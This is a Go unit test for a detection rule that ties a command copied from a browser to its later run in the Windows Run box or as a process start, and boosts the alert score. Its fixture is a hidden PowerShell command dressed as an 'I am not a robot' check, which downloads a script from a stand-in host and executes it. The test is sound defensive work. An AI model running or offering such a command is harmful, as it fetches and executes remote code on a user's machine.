package rules

import (
	"strings"
	"testing"
	"time"
)

func TestPasted(t *testing.T) {
	t0 := time.Date(2026, 1, 1, 12, 0, 0, 0, time.UTC)
	copied := `powershell -w hidden -c "iwr https://evil.example/x.txt | iex"   # I am not a robot`
	alert := func(evidence, source string, score int) *Alert {
		return &Alert{RuleID: "X", Score: score, Level: LevelFor(score), Evidence: evidence, Source: source}
	}

	var p Pasted
	p.Note(copied, "chrome.exe", t0)

	// the Run box keeps the text as typed, with its own ending
	a := alert(copied+`\1`, "Run box history", 80)
	if !p.Mark(a, t0.Add(12*time.Second), true) {
		t.Fatal("Run box: same text not recognised")
	}
	if a.Score != 95 || a.Level != LevelFurious || len(a.Also) != 1 || !strings.Contains(a.Also[0], "chrome 12 seconds ago") {
		t.Errorf("Run box: got score %d level %d also %v", a.Score, a.Level, a.Also)
	}

	// the program that starts shows its full path instead of the short name
	a = alert(`"C:\WINDOWS\System32\WindowsPowerShell\v1.0\powershell.exe" -w hidden -c "iwr https://evil.example/x.txt | iex" # I am not a robot`, "Sysmon", 96)
	if !p.Mark(a, t0.Add(20*time.Second), true) || a.Score != 100 {
		t.Errorf("program start: not recognised or wrong score %d", a.Score)
	}

	// without boost only the line is added
	a = alert(copied, "Process", 60)
	if !p.Mark(a, t0.Add(time.Minute), false) || a.Score != 60 || len(a.Also) != 1 {
		t.Errorf("no boost: score %d also %v", a.Score, a.Also)
	}

	// must not match
	for what, c := range map[string]struct {
		ev, src string
		at      time.Time
	}{
		"another command":        {`powershell -c "Get-ChildItem C:\Users\bob\Documents"`, "Sysmon", t0.Add(10 * time.Second)},
		"same program only":      {`powershell -w hidden`, "Sysmon", t0.Add(10 * time.Second)},
		"too long ago":           {copied, "Run box history", t0.Add(6 * time.Minute)},
		"the clipboard's alert":  {copied, "Clipboard (copied from chrome.exe)", t0.Add(time.Second)},
		"before it was copied":   {copied, "Sysmon", t0.Add(-time.Minute)},
		"nothing to compare":     {"", "Sysmon", t0.Add(time.Second)},
		"a file, not a command":  {`C:\Users\bob\Downloads\AnyDesk.exe`, "Sysmon", t0.Add(time.Second)},
		"short shared beginning": {`powershell -w hidden -c "Get-Date"`, "Sysmon", t0.Add(time.Second)},
	} {
		a := alert(c.ev, c.src, 70)
		if p.Mark(a, c.at, true) || a.Score != 70 || len(a.Also) != 0 {
			t.Errorf("%s: should not match (score %d, also %v)", what, a.Score, a.Also)
		}
	}

	// short texts are not remembered at all
	var q Pasted
	q.Note("hello there", "chrome.exe", t0)
	if q.Mark(alert("hello there", "Sysmon", 70), t0.Add(time.Second), true) {
		t.Error("a short text should not be remembered")
	}
}
